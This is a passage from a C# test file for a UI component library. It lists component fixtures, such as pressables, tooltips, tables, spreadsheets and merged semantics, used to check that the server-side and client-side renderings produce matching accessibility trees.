            new Primitives.Theme(BrandColours, new Text("Pricing"))), NoPresses),
        ("theme-colours-under-a-hover", new Box(new BoxStyle { Hover = new StyleDiff { Foreground = Theme.LinkColor } },
            new Primitives.Theme(BrandColours, new Pressable(new Text("Pricing"), () => { }))), NoPresses),
        // A state a picture shows is the box's foreground at rest, and one a disabled control never enters is no foreground.
        ("theme-colours-under-a-pictured-hover", new Simulated(SimulatedState.Hovered,
            new Box(new BoxStyle { Hover = new StyleDiff { Foreground = Theme.LinkColor } },
                new Primitives.Theme(BrandColours, new Text("Pricing")))), NoPresses),
        ("theme-colours-in-a-disabled-control-pictured-pressed", new Pressable(new Simulated(SimulatedState.Hovered | SimulatedState.Pressed,
            new Box(new BoxStyle { Hover = new StyleDiff { Foreground = Theme.LinkColor }, Pressed = new StyleDiff { Foreground = Theme.LinkColor } },
                new Primitives.Theme(BrandColours, new Text("Pricing")))), () => { }, disabled: true), NoPresses),
        ("theme-colours-on-a-collapsing-header", new Pinned(new Primitives.Theme(BrandColours, new Box(
            new BoxStyle { Collapsed = new StyleDiff { Foreground = Theme.LinkColor } }, new Text("Pricing")))) { CollapseExtent = 144 }, NoPresses),
        // A section around a sideways view is written on the view, and one in it on what it holds, inside the view's room, which
        // carries neither (#2938).
        ("theme-colours-around-and-in-a-sideways-view", new Primitives.Theme(BrandColours, new ScrollView(new Primitives.Theme(StatedColours,
            new Box(new BoxStyle { Width = SizeValue.Fill, MinWidth = 900 }, new Text("Pricing"))), ScrollAxis.Horizontal)
        {
            FillViewport = true,
        }), NoPresses),
        // A child centred by a start at half the stack and a shift of half itself back: the shift moves
        // toward the end through the token sheet's --eq-inline, so it stays centred in both directions.
        ("shifted-centre", ShiftedCentre(), NoPresses),

        // A BROAD sweep of the library. Every one of these has a twin whose constructor mirrors
        // the C# one parameter for parameter, so the same arguments build the same component on
        // both sides — which is what makes a difference in the lowered tree mean something.
        ("badge", new Badge(7), NoPresses),
        ("badge-overflow", new Badge(140, 99, Variant.Primary), NoPresses),
        ("card", new Card(new Text("body", TypeRole.BodyM, Theme.TextPrimary)), NoPresses),
        ("checkbox-on", new Checkbox(true, null, "Accept"), NoPresses),
        ("checkbox-off", new Checkbox(false), NoPresses),
        ("chip", new Chip("Filter"), NoPresses),
        ("chip-selected", new Chip("Chosen", ChipKind.Filter, true), NoPresses),
        ("divider", new Divider(), NoPresses),
        ("divider-vertical", new Divider(DividerInset.None, DividerAxis.Vertical), NoPresses),
        ("banner", new Banner(Variant.Destructive, "Careful", "Something needs attention"), NoPresses),
        // Its LIVE REGION is the reason it is here: the Banner's was cross-pinned and the Toast's
        // was asserted on this side only, so the twin could have lowered a non-modal layer with no
        // region at all and stayed green. Found by a review of the PR that added both.
        ("toast", new Toast("Card removed", Variant.Info, "Undo", () => { }), NoPresses),
        ("stepper", new Stepper(3), NoPresses),
        ("stepper-labelled", new Stepper(3, label: "quantity"), NoPresses),
        ("pagination", new Pagination(5, 2), NoPresses),
        ("page-indicator", new PageIndicator(4, 1), NoPresses),
        ("tooltip", new Tooltip(new Text("hover", TypeRole.BodyM, Theme.TextPrimary), "the tip"), NoPresses),
        // A pressable around one button is that button (#2319), and both producers put on it what is said of the
        // pressable: a tooltip's description, the wrapper being no stop; never a label with no words over the button's
        // own; and nothing for a link, which a pressable does not lend itself to.
        ("tooltip-around-a-lent-pressable", new Tooltip(
            new Pressable(new IconButton(new Icon(Icons.Info), "Help"), () => { }), "Opens the help"), NoPresses),
        ("pressable-with-an-empty-label-around-a-button",
            new Pressable(new IconButton(new Icon(Icons.Info), "Help"), () => { }, label: ""), NoPresses),
        // What a panel hangs from is no box that only holds its trigger, closed as open (#2747).
        ("pressable-around-a-trigger", new Pressable(new Anchored(
            new IconButton(new Icon(Icons.Info), "Help"), new Text("the panel")), () => { }, label: "Open"), NoPresses),
        ("pressable-around-a-link", new Pressable(
            new Link("/help", new Icon(Icons.Info)), () => { },
            label: "Help"), NoPresses),
        ("pressable-around-a-pressable-around-a-link", new Pressable(
            new Pressable(new Link("/help", new Icon(Icons.Info)), () => { }), () => { },
            label: "Open"), NoPresses),
        ("pressable-around-a-yielded-checkbox", new Pressable(
            new Pressable(new Link("/help", new Icon(Icons.Info)), () => { }, role: PressableRole.Checkbox),
            () => { },
            label: "Open"), NoPresses),
        // One that may not take the keyboard is its button all the same, whose place in the Tab order stands (#2646).
        ("pressable-that-takes-no-keyboard-around-a-button", new Pressable(
            new IconButton(new Icon(Icons.Info), "Help"), () => { },
            label: "Open", canRequestFocus: false), NoPresses),
        ("pressable-around-a-disabled-yielded-pressable", new Pressable(
            new Pressable(new Link("/help", new Icon(Icons.Info)), () => { }, disabled: true),
            () => { }, label: "Open"), NoPresses),
        // A pressable around one control and nothing else says so by a class, which makes it as wide as the control (#2763):
        // through what draws no box, and around another that says it. One that holds more, or a box, does not.
        ("pressable-around-a-button-in-view", new Pressable(new InView(new Button("Save"), _ => { }), () => { }), NoPresses),
        ("pressable-around-a-pressable-around-a-button", new Pressable(
            new Pressable(new Button("Save"), () => { }), () => { }), NoPresses),
        ("pressable-around-a-button-and-a-text", new Pressable(Stack(Space.S2,
            new Button("Save"), new Text("now", TypeRole.BodyM, Theme.TextPrimary)), () => { }), NoPresses),
        // Nor does one around a button as wide as its parent, which it would leave no width to ask for, in one arm of an
        // adaptive node either. A disabled one hugs its button as an enabled one does.
        ("pressable-around-a-full-width-button", new Pressable(
            new InView(new Button("Save", expand: true), _ => { }), () => { }), NoPresses),
        ("pressable-around-a-button-that-fills-in-one-arm", new Pressable(
            new AdaptiveNode(new Button("Save", expand: true), medium: new Button("Save")), () => { }), NoPresses),
        ("pressable-around-a-button-in-every-arm", new Pressable(
            new AdaptiveNode(new Button("Save"), medium: new Button("Save now")), () => { }), NoPresses),
        ("pressable-disabled-around-a-button", new Pressable(new Button("Save"), () => { }, disabled: true), NoPresses),
        ("pressable-around-a-box-around-a-button", new Pressable(
            new Box(new BoxStyle { Padding = EdgeInsets.All(8) }, new Button("Save")), () => { }), NoPresses),
        // Whether it is selected is a button's to say, in aria-pressed, and no other role's (#2803).
        ("selected-pressable-around-a-control", Stack(Space.S2,
            new Pressable(new Pressable(new Text("Income"), () => { }), () => { }, selected: true),
            new Pressable(new Pressable(new Text("Income"), () => { }, role: PressableRole.Checkbox), () => { }, selected: true),
            new Pressable(new Pressable(new Text("Income"), () => { }, role: PressableRole.Switch), () => { }, selected: true),
            new Pressable(new Pressable(new Link("/help", new Icon(Icons.Info)), () => { }), () => { }, selected: true)), NoPresses),
        // A radio and an option have no expanded state in ARIA, of their own or lent, and every other control has.
        ("expanded-choices", Stack(Space.S2,
            new Pressable(new Text("Daily"), () => { }, role: PressableRole.Radio, expanded: true),
            new Pressable(new Text("Lisbon"), () => { }, role: PressableRole.Option, expanded: true),
            new Pressable(new Pressable(new Text("Lisbon"), () => { }, role: PressableRole.Option), () => { }, expanded: true),
            new Pressable(new Pressable(new Text("Income"), () => { }, role: PressableRole.Checkbox), () => { }, expanded: true)), NoPresses),
        // What says something of its own around a control is no box that only holds it: the pressable is a button of its own.
        ("pressable-around-a-host-around-a-control", Stack(Space.S2,
            new Pressable(new Group(new Pressable(new Text("Go"), () => { }), label: "Trip"), () => { }, label: "Open", selected: true),
            new Pressable(new Group(new Pressable(new Text("Go"), () => { })), () => { }, label: "Open"),
            new Pressable(new LiveRegion(new Pressable(new Text("Go"), () => { })), () => { }, label: "Open"),
            new Pressable(new Semantics(new Pressable(new Text("Go"), () => { }), label: "Trip"), () => { }, label: "Open"),
            new Pressable(new Adjustable(new Pressable(new Text("Go"), () => { }, role: PressableRole.Radio), _ => { },
                role: AdjustableRole.Radiogroup), () => { }, label: "Open")), NoPresses),
        // A pressable around a field is no button of its own, which may hold none (#2819).
        ("pressable-around-a-field", Stack(Space.S2,
            new Pressable(new TextEntry("Lisbon", _ => { }), () => { }),
            new Pressable(new TextEntry("Lisbon", _ => { }, lines: 3), () => { }),
            new Pressable(new TextInput("Lisbon", _ => { }), () => { })), NoPresses),
        // A text with no words says nothing, and holds nothing (#2100).
        ("texts-with-no-words", Stack(Space.S2,
            new Text(""),
            new Text("", spans: [new TextRun("Lisbon"), new TextRun("")]),
            new Tooltip(new Text("hover"), new Text("")),
            new MergeSemantics(new Text(""), 1)), NoPresses),
        // A text with a list of runs that has none is its own words.
        ("text-with-no-runs", new Text("Lisbon", spans: []), NoPresses),
        // Nor does a name with none say anything: a glyph or a drawing whose label is empty is decoration.
        ("names-with-no-words", Stack(Space.S2,
            new Pressable(new Text("Income"), () => { }, label: ""),
            new Pressable(new Pressable(new Link("/help", new Icon(Icons.Info)), () => { }, label: ""), () => { }, label: "Open"),
            new Link("/help", new Text("Help"), label: ""),
            new Icon(Icons.Info, label: ""),
            new Drawing(new VectorDrawing(0, 0, 10, 10,
                [new VectorShape("M0 0 L10 0 L0 10 Z", VectorPaint.Solid(new Color(17, 24, 39, 255)))]), 10, label: ""),
            new Drawing(new VectorDrawing(0, 0, 10, 10,
                [new VectorShape("M0 0 L10 0 L0 10 Z", VectorPaint.Solid(new Color(17, 24, 39, 255))) { Label = "", OnPressed = () => { } }]), 10, label: ""),
            new Overlay(new Text("Saved"), label: ""),
            new CameraPreview(new Feed(), 320, 240)), NoPresses),
        // A message the markup escapes (#1613): the server hashes the words as they are, never as escaped, so its id is the browser's.
        ("tooltip-escaped-message", new Tooltip(new Text("save", TypeRole.BodyM, Theme.TextPrimary), "Save & close <now>"), NoPresses),
        // Two tooltips whose messages are components (#1613): the id hashes the words of the LOWERED panel, which a
        // component says only once built, so the server's ids are the ones the client writes and neither shares one.
        ("tooltips-component-messages", Stack(Space.S2,
            new Tooltip(new Text("one", TypeRole.BodyM, Theme.TextPrimary), new Button("Save")),
            new Tooltip(new Text("two", TypeRole.BodyM, Theme.TextPrimary), new Button("Discard"))), NoPresses),
        // A panel with no words is named by its place in the tree, the same step on both sides.
        ("tooltip-empty-message", Stack(Space.S2,
            new Tooltip(new Text("one", TypeRole.BodyM, Theme.TextPrimary), new Box(new BoxStyle { Width = 8 })),
            new Tooltip(new Text("two", TypeRole.BodyM, Theme.TextPrimary), new Box(new BoxStyle { Width = 8 }))), NoPresses),
        ("tabs", new Tabs(["One", "Two", "Three"], 1), NoPresses),
        ("search-field", new SearchField("term"), NoPresses),
        ("text-input", new TextInput("value", null, "Label"), NoPresses),
        // A kind and the affixes beside the entry (#1761), and the two fields built on them (#1764).
        ("text-input-kind", new TextInput("a@b", null, "E-mail", helper: "Where the receipt goes",
            kind: TextEntryKind.Email, prefix: "to", suffix: "@work"), NoPresses),
        // A field that takes text: its input is declared on the server, so the twin must wire it (#1985).
        ("text-input-typed", new TextInput("value", _ => { }, "Label", helper: "Typed into"), NoPresses),
        // A field of several lines (#2836), with something on every side of its text: a leading glyph, both affixes and a
        // trailing node, each in a cell beside the first line.
        ("text-input-lines", new TextInput("one\ntwo", _ => { }, "Message", helper: "Typed into", leading: new Icon(Icons.Mail),
            prefix: "to", suffix: "all", trailing: new Icon(Icons.Info), lines: 4), NoPresses),
        ("money-input", new MoneyInput(123450, null, "Price", Currency.Euro, helper: "VAT included"), NoPresses),
        ("number-input", new NumberInput(3, null, "Lead time", "days", 1, 30, helper: "Working days"), NoPresses),
        ("radio-group", new RadioGroup(["a", "b"], 0), NoPresses),
        // A group named by its title (#1607): the title is a part beside the group, which both producers take as a
        // nameable control, so the group's aria-labelledby names the part's id.
        ("radio-group-named-by-its-title", new RadioGroup(["a", "b"], 0, _ => { }, "Plan"), NoPresses),
        // A titled checkbox is named by its title's part inside it, so a heading beside two of them names the group
        // around them; and a disabled radio group is no group, so its heading is no part and leaves the group's name
        // alone (#1607).
        ("titled-checkboxes-beside-a-heading", new Group(Stack(8,
            new LabelPart(new Text("Notifications", TypeRole.Label, Theme.TextPrimary)),
            new Checkbox(false, () => { }, "Email"), new Checkbox(true, () => { }, "SMS"))), NoPresses),
        ("disabled-radio-group-beside-a-heading", new Group(Stack(8,
            new LabelPart(new Text("Delivery", TypeRole.Label, Theme.TextPrimary)),
            new RadioGroup(["a", "b"], 0, _ => { }, "Shipping", disabled: true))), NoPresses),
        ("empty-state", new EmptyState(new Icon(Icons.Search), "Nothing here", "Try another term"), NoPresses),
        // A glyph that fills by the even-odd rule says so on its path, on both sides (#1210).
        ("icon-even-odd", new Icon(new IconGlyph("ring", "M12 2a10 10 0 1 0 0 20a10 10 0 1 0 0-20zM12 7a5 5 0 1 0 0 10a5 5 0 1 0 0-10z", EvenOdd: true)), NoPresses),

        // COMPOSITES: the components that build a tree rather than a control. They have the most
        // structure, so the most surface on which two lowerings can quietly disagree — and every
        // one of them takes an ITEM type whose twin has to line up as well.
        ("menu-closed", new Menu(new Button("Open"), [new MenuItem("One"), new MenuItem("Two")]), NoPresses),
        ("context-menu-closed", new ContextMenu(new Text("row", TypeRole.BodyM, Theme.TextPrimary),
            [new MenuItem("Rename"), new MenuItem("Delete") { Destructive = true }]), NoPresses),
        ("dialog", new Dialog("Delete this?", "It cannot be undone.",
            [new DialogAction("Cancel", null, Variant.Ghost), new DialogAction("Delete")]), NoPresses),
        ("list-item", new ListItem("Title", "and a subtitle"), NoPresses),
        ("list-view", new ListView(3, 48f, index =>
            new Text($"row {index}", TypeRole.BodyM, Theme.TextPrimary)), NoPresses),
        ("table", new Table(["Name", "Size"], [["a", "1"], ["b", "2"]]), NoPresses),
        ("data-table", new DataTable(
            [new DataColumn("Name", GridTrack.Flex()), new DataColumn("Size", GridTrack.Fixed(80), TextAlignment.End)],
            [new DataRow("a", [new Text("alpha", TypeRole.BodyM, Theme.TextPrimary),
                               new Text("1", TypeRole.BodyM, Theme.TextPrimary)])]), NoPresses),
        // A list and tables with a style of their own and builders (#1614): the list lays its style over its rows
        // through a theme for the subtree and a row's own wins, the builders draw the headings and the cells, and a
        // builder's heading with no colour takes the heading's, the sorted one for the sorted column.
        ("list-with-a-style", new List([new ListItem("Inbox"), new ListItem("Sent", style: new ListTheme { ItemHeight = 71 })],
            style: new ListTheme { ItemHeight = 61 }), NoPresses),
        ("table-with-builders", new Table(["Name", "Size"], [["a", "1"]],
            headerBuilder: i => new Text(i == 0 ? "Who" : "How much", TypeRole.BodyM, Theme.TextPrimary),
            cellBuilder: (_, column) => column == 1
                ? new Icon(Icons.Check)
                : new Text("alpha", TypeRole.BodyM, Theme.TextPrimary),
            style: new TableTheme { RowMinHeight = 53 }), NoPresses),
        ("data-table-header-builder", new DataTable(
            [new DataColumn("Name", GridTrack.Flex(), Sortable: true),
             new DataColumn("Size", GridTrack.Fixed(80), TextAlignment.End, Sortable: true)],
            [new DataRow("a", [new Text("alpha", TypeRole.BodyM, Theme.TextPrimary),
                               new Text("1", TypeRole.BodyM, Theme.TextPrimary)])],
            headerBuilder: i => new Text(i == 0 ? "Who" : "How much"),
            style: new TableTheme { DataRowHeight = 59 })
        {
            SortColumn = 1,
            SortDirection = SortDirection.Ascending,
            OnSort = _ => { },
        }, NoPresses),
        // A table whose app keeps its columns' order and widths (#1538): the columns drawn in the app's order and
        // the cells under them, the header a horizontal sortable of its headings in the SDK's words, and a
        // separator around a draggable edge at the fixed column's heading, beside its item.
        ("data-table-columns", new DataTable(
            [new DataColumn("Name", GridTrack.Flex()), new DataColumn("Size", GridTrack.Fixed(80), TextAlignment.End)],
            [new DataRow("a", [new Text("alpha", TypeRole.BodyM, Theme.TextPrimary),
                               new Text("1", TypeRole.BodyM, Theme.TextPrimary)])])
        {
            ColumnOrder = [1, 0],
            OnColumnsReordered = _ => { },
            OnColumnResized = (_, _) => { },
        }, NoPresses),
        // A TABLE VIEW at offset zero (#982): the four bands of cells, the four of marks and both
        // scrollbars, each cell placed in its band, and a mark over the corner cut into one piece per
        // band it reaches. The after-pass moves the layers by transform; what both sides write is the
        // boxes it starts from, which hydration adopts by their class hashes.
        ("table-view", TableGrid(), NoPresses),
        // A TABLE and a GRID (#1081): the rows, last, owning their cells across the bands by id, each cell
        // with its role and column, the corner among the columns' headers, an empty cell still a cell, and in
        // the grid the selection and the current cell.
        ("table-view-table", TableAs(TableRole.Table), NoPresses),
        ("table-view-grid", TableAs(TableRole.Grid), NoPresses),
        // One that declines the focus: no Tab stop of its own on either side.
        ("table-view-unfocusable", new TableView(new UniformTableSpans(3, 28), new UniformTableSpans(2, 96),
            (row, column) => new Text($"{row}:{column}", TypeRole.Caption, Theme.TextPrimary),
            pinnedRows: 1,
            canRequestFocus: false), NoPresses),
        // A SPREADSHEET (#995): the sheet's surface around the table it composes, the headers pinned, a
        // value in a cell, and a range selected, so the band, the ring and the fill handle are marks.
        ("spreadsheet", Sheet(), NoPresses),
        ("spreadsheet-editing", new eQuantic.UI.Spreadsheets.Spreadsheet(Editing(),
            width: SizeValue.Fill,
            height: SizeValue.Fixed(240)), NoPresses),
        // Two spreadsheets on one page, two tables with no label, two group table views with none, and two
        // calendars of one month: every spreadsheet is labelled alike, an unlabelled table view hashed the empty
        // string, a group's reading order owns its cells as a table's does (#1331), and a calendar is labelled by
        // its month, so their cells shared ids. Each owns its own now (#1115, #1426).
        ("two-spreadsheets", Stack(8, Sheet(), Sheet()), NoPresses),
        ("two-unlabelled-tables", Stack(8, Unlabelled(), Unlabelled()), NoPresses),
        ("two-unlabelled-group-tables", Stack(8, UnlabelledGroup(), UnlabelledGroup()), NoPresses),
        ("two-calendars", Stack(8, new eQuantic.UI.Components.Calendar(new DateOnly(2026, 7, 17)),
            new eQuantic.UI.Components.Calendar(new DateOnly(2026, 7, 17))), NoPresses),
        ("formula-bar", new eQuantic.UI.Spreadsheets.FormulaBar(Editing()), NoPresses),
        ("name-box", new eQuantic.UI.Spreadsheets.NameBox(Editing()), NoPresses),
        // A Go To that named nothing (#1078): the box invalid and described, and the message in the panel's region.
        ("name-box-invalid", new eQuantic.UI.Spreadsheets.NameBox(NamedNothing()), NoPresses),
        ("status-bar", new eQuantic.UI.Spreadsheets.StatusBar(Summing()), NoPresses),
        ("status-bar-general", new eQuantic.UI.Spreadsheets.StatusBar(Summing("123456789012", "1", "2")), NoPresses),
        ("status-bar-small", new eQuantic.UI.Spreadsheets.StatusBar(Summing("0.0000000001", "-0.0000000003", "text")), NoPresses),
        ("popover-closed", new Popover(new Button("Info"),
            new Text("the content", TypeRole.BodyM, Theme.TextPrimary), false), NoPresses),
        ("drawer-open", new Drawer(new Text("side", TypeRole.BodyM, Theme.TextPrimary), true), NoPresses),
        ("accordion", new Accordion([
            new AccordionItem("First") { Content = new Text("one", TypeRole.BodyM, Theme.TextPrimary) },
            new AccordionItem("Second") { Content = new Text("two", TypeRole.BodyM, Theme.TextPrimary) },
        ]), NoPresses),

        // DRIVEN: the state has to move the same way on both sides, and one lowering cannot show
        // that. Opening a Select and switching an Accordion's open section are the two smallest
        // changes of state that rewrite a subtree.
        ("select-opens", new Select(["alpha", "beta", "gamma"], 0), [0]),
        // A grouped Select opened (#677): the listbox holds the ungrouped option, then the labelled
        // group with its heading and its options, numbered across the group on both producers.
        ("select-grouped-opens", new Select(["Lisboa"], 0, groups: [new OptionGroup("A seguir", ["Braga", "Faro"])]), [0]),
        // A subtree heard as one stop, or passed over (#1567): the parts a merge hides and the ids its stop is
        // named by, and the host an exclusion marks, written alike by both producers.
        ("merge-a-checkbox-and-its-description", new MergeSemantics(Line(false,
            new Checkbox(true, title: "Agree"), new Text("to the terms", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        ("merge-read-content", new MergeSemantics(Line(false,
            new Text("Total", TypeRole.BodyM, Theme.TextPrimary),
            new ExcludeSemantics(new Text("JD", TypeRole.BodyM, Theme.TextPrimary)),
            new Text("42 EUR", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        // A merge that is a HEADING (#1611): the host is an h{level} while everything inside is phrasing and a div
        // with role="heading" when it is not, and the two producers decide it alike, from the markup they wrote.
        ("merge-a-heading-over-a-text", new MergeSemantics(new Text("Inbox", TypeRole.Title, Theme.TextPrimary), 1), NoPresses),
        ("merge-a-heading-over-a-row", new MergeSemantics(Line(false,
            new Text("Acme", TypeRole.Title, Theme.TextPrimary), new Text("beta", TypeRole.Caption, Theme.TextPrimary)), 1), NoPresses),
        ("merge-a-heading-over-an-image", new MergeSemantics(new Image("/logo.png", 96, 24, label: "Acme"), 1), NoPresses),
        ("merge-a-heading-keeps-a-control", new MergeSemantics(Line(false,
            new Text("Inbox", TypeRole.Title, Theme.TextPrimary), new Pressable(new Text("Close", TypeRole.BodyM, Theme.TextPrimary), () => { })), 2), NoPresses),
        // And one that says nothing is no heading (#2060): a title of spaces, and one made only of controls.
        ("merge-a-heading-with-nothing-to-say", new MergeSemantics(new Text("  ", TypeRole.Title, Theme.TextPrimary), 1), NoPresses),
        ("merge-a-heading-of-controls-alone", new MergeSemantics(Line(false,
            new Pressable(new Text("Choose an account", TypeRole.BodyM, Theme.TextPrimary), () => { })), 1), NoPresses),
        ("merge-a-heading-that-is-a-link", new MergeSemantics(new Text("", TypeRole.Title, Theme.TextPrimary,
            spans: [new TextRun("Acme") { Destination = "/home" }]), 1), NoPresses),
        // Named by its author, over a control or not, and what an inner merge already made one control of.
        ("merge-a-heading-of-a-group-over-a-picture", new MergeSemantics(new Group(new Image("/logo.png", 96, 24),
            label: "Acme"), 1), NoPresses),
        ("merge-a-heading-around-a-merged-group", new MergeSemantics(new MergeSemantics(new Group(
            new Pressable(new Text("Choose", TypeRole.BodyM, Theme.TextPrimary), () => { }),
            label: "Acme")), 1), NoPresses),
        ("merge-a-heading-around-a-merged-named-link", new MergeSemantics(new MergeSemantics(new Semantics(
            new Link("/", new Image("/logo.png", 96, 24)),
            label: "Acme")), 1), NoPresses),
        ("merge-a-heading-over-a-picture-named-with-spaces", new MergeSemantics(new Image("/logo.png", 96, 24, label: "  "), 1), NoPresses),
        ("merge-a-heading-named-over-a-link", new MergeSemantics(new Semantics(
            new Link("/", new Image("/logo.png", 96, 24)),
            label: "Acme"), 1), NoPresses),
        ("merge-a-heading-of-a-named-group", new MergeSemantics(new Group(Line(false,
            new Text("beta", TypeRole.Caption, Theme.TextPrimary),
            new Pressable(new Text("Choose", TypeRole.BodyM, Theme.TextPrimary), () => { })),
            label: "Acme"), 1), NoPresses),
        ("merge-a-heading-around-a-merged-link", new MergeSemantics(new MergeSemantics(new Text("", TypeRole.Title, Theme.TextPrimary,
            spans: [new TextRun("Welcome to "), new TextRun("Acme") { Destination = "/home" }])), 1), NoPresses),
        // The navigation's content half (#1611): a title that is not a string, and destinations that are nodes.
        ("app-bar-row-title", new AppBar(Line(false, new Text("Acme"), new Text("beta", TypeRole.Caption)),
            actions: [new IconButton(new Icon(Icons.Search), "Search"), new Text("Help")]), NoPresses),
        // Both bars of a wide window: the list's title names the screen and the detail's is one level under (#2675).
        ("list-detail-titles", new ListDetail(() => new Text("The list"), () => new Text("The message"),
            listTitle: () => "Inbox", title: () => "Message"), NoPresses),
        ("bottom-navigation-node-icons", new BottomNavigation(
        [
            new(new Icon(Icons.Person), "Home", new Icon(Icons.Heart)) { BadgeCount = 2 },
            new(new Icon(new IconGlyph("pack", "M1 1h3v3H1z")), "Pack"),
            new(new Icon(Icons.Mail, color: Theme.TextPrimary), "Mail"),
        ], 0), NoPresses),
        // The element each row of a grid is lowered inside carries the row's key, and none where the row has none: the key
        // the build of a row that is a component gives its own root stays on that root (#2566).
        ("navigable-keyed-rows", new Navigable(_ => { },
                [GridRow(null, "Name"), GridRow("a", "Ada"), GridRow("b", "Bo"), new Building(GridRow("c", "Cy"))],
                "People", hasHeaderRow: true), NoPresses),
        // So does the cell a stack lowers a layer in, and the wrapper a custom layout lowers a LayoutId in (#2566).
        ("stack-keyed-layers", Stacked(
            new Text("Under", TypeRole.BodyM, Theme.TextPrimary) { Key = "a" },
            new Text("Between", TypeRole.BodyM, Theme.TextPrimary),
            new Positioned(new Text("Over", TypeRole.BodyM, Theme.TextPrimary), top: 0) { Key = "b" },
            new Building(new Text("Built", TypeRole.BodyM, Theme.TextPrimary) { Key = "c" })), NoPresses),
        ("custom-layout-keyed-children", Placed(
            new LayoutId("first", new Text("First", TypeRole.BodyM, Theme.TextPrimary)) { Key = "a" },
            new LayoutId("second", new Text("Second", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        ("exclude-a-subtree", Line(false,
            new ExcludeSemantics(new Text("Decoration", TypeRole.BodyM, Theme.TextPrimary)),
            new Text("Shown", TypeRole.BodyM, Theme.TextPrimary)), NoPresses),
        ("exclude-not-excluding",
            new ExcludeSemantics(new Text("Read", TypeRole.BodyM, Theme.TextPrimary), excluding: false), NoPresses),
        // A dialog named by the part that titles it (#1916): the part's host, its id scoped by its path, and the
        // layer's aria-labelledby beside its label, written alike by both producers. A part outside every layer
        // takes no id.
        ("layer-titled-by-its-part", new Overlay(Stack(8,
            new LabelPart(new Text("Rename file", TypeRole.Title, Theme.TextPrimary)),
            new Text("The name is shared.", TypeRole.BodyM, Theme.TextPrimary)),
            label: "Settings"), NoPresses),
        ("part-outside-every-layer", new LabelPart(new Text("Orders", TypeRole.BodyM, Theme.TextPrimary)), NoPresses),
        // A part inside a part is words of the outer one, so the layer lists the outer part alone.
        ("layer-titled-by-a-part-inside-a-part", new Overlay(new LabelPart(Line(false,
            new LabelPart(new Text("Rename", TypeRole.Title, Theme.TextPrimary)),
            new Text("file", TypeRole.Title, Theme.TextPrimary)))), NoPresses),
        // The other nameables (#1916): a field named by the label beside it and described after its own description, a
        // group named by its part, and a checkbox named by the part beside it.
        ("field-named-and-described-by-its-parts", Stack(8,
            new LabelPart(new Text("Email", TypeRole.Label, Theme.TextPrimary)),
            new TextEntry("", _ => { }, description: "Required"),
            new DescriptionPart(new Text("We never share it.", TypeRole.Caption, Theme.TextPrimary))), NoPresses),
        ("group-named-by-its-part", new Group(Stack(8,
            new LabelPart(new Text("Shipping", TypeRole.Title, Theme.TextPrimary)),
            new Text("Two days", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        ("checkbox-named-by-the-part-beside-it", Line(false,
            new Pressable(new Box(new BoxStyle { Width = 22, Height = 22 }), () => { },
                role: PressableRole.Checkbox,
                selected: true),
            new LabelPart(new Text("I accept", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        // A part named by its author (#1935): a host with role="img" and its label over a glyph and a dot, written alike
        // by both producers; with no label, a host with no role; inside a merge, one part the stop is named by, its
        // hidden glyph notwithstanding.
        ("part-named-by-its-author", Line(false,
            new Semantics(Line(false, new Icon(Icons.Mail), new Box(new BoxStyle { Width = 8, Height = 8 })),
                label: "Inbox"),
            new Text("Shown", TypeRole.BodyM, Theme.TextPrimary)), NoPresses),
        ("part-with-no-name", new Semantics(new Text("Draft", TypeRole.BodyM, Theme.TextPrimary)), NoPresses),
        ("merge-a-named-part", new MergeSemantics(Line(false,
            new Semantics(Line(false, new Icon(Icons.Warning), new Box(new BoxStyle { Width = 8, Height = 8 })),
                label: "Warning"),
            new Text("Disk almost full", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        // A merge around a container, and a part that is a merge (#2856): the container a part or its author names is
        // hidden with its words, and one that holds a control keeps its role, with a heading level and without. A layer
        // lists its title's words.
        ("merge-a-set-of-radios-a-part-names", new MergeSemantics(NamedByItsPart(content =>
            new Adjustable(content, _ => { }, role: AdjustableRole.Radiogroup))), NoPresses),
        ("merge-a-heading-around-a-set-of-radios-a-part-names", new MergeSemantics(NamedByItsPart(content =>
            new Adjustable(content, _ => { }, role: AdjustableRole.Radiogroup)), 2), NoPresses),
        ("merge-a-group-a-part-names", new MergeSemantics(NamedByItsPart(content => new Group(content))), NoPresses),
        ("merge-a-heading-around-a-group-a-part-names", new MergeSemantics(NamedByItsPart(content => new Group(content)), 2), NoPresses),
        ("merge-a-live-region-a-part-names", new MergeSemantics(NamedByItsPart(content => new LiveRegion(content))), NoPresses),
        ("merge-a-heading-around-a-live-region-a-part-names", new MergeSemantics(NamedByItsPart(content => new LiveRegion(content)), 2), NoPresses),
        ("merge-a-group-its-author-named", new MergeSemantics(Line(false,
            new Group(new Text("Monthly", TypeRole.BodyM, Theme.TextPrimary), "Plan"),
            new Text("Billing", TypeRole.BodyM, Theme.TextPrimary))), NoPresses),
        ("merge-a-group-named-twice", new MergeSemantics(NamedByItsPart(content => new Group(content, "Settings"))), NoPresses),
        ("merge-a-group-that-holds-a-control", new MergeSemantics(NamedByItsPart(content => new Group(Line(false, content,
            new Pressable(new Text("Change", TypeRole.BodyM, Theme.TextPrimary), () => { }))))), NoPresses),
        ("layer-titled-by-a-merge", new Overlay(new LabelPart(Line(false,
            new MergeSemantics(new Text("Rename", TypeRole.Title, Theme.TextPrimary), 2),
            new Text("file", TypeRole.Title, Theme.TextPrimary)))), NoPresses),
        // A merge says each word it holds once: a control's name and its description where they stand, a text's link among
        // the text's words, a table's cell read into, and nothing of a layer over the page. A merge around another one, or
        // around a heading that holds the control, reads them the same way.
        ("merge-a-setting", new MergeSemantics(Setting()), NoPresses),
        ("merge-a-merged-setting", new MergeSemantics(Line(false, new MergeSemantics(Setting()), Body("home"))), NoPresses),
        ("merge-a-consent-that-links", new MergeSemantics(Line(false, Ticked(), new LabelPart(new Text("", TypeRole.BodyM, Theme.TextPrimary,
            spans: [new TextRun("I accept the "), new TextRun("terms") { Destination = "/terms" }])), Body("today"))), NoPresses),
        ("merge-a-table", new MergeSemantics(Cells(new Group(Line(false, new LabelPart(Body("Plan")), Body("Monthly"))),
            Line(false, new LabelPart(Body("Mail")), new TextEntry("", _ => { })))), NoPresses),
        ("merge-a-dialog-inside", new MergeSemantics(Line(false, Body("Backup"), new Group(new Overlay(Body("Copying"), label: "Copy")))), NoPresses),
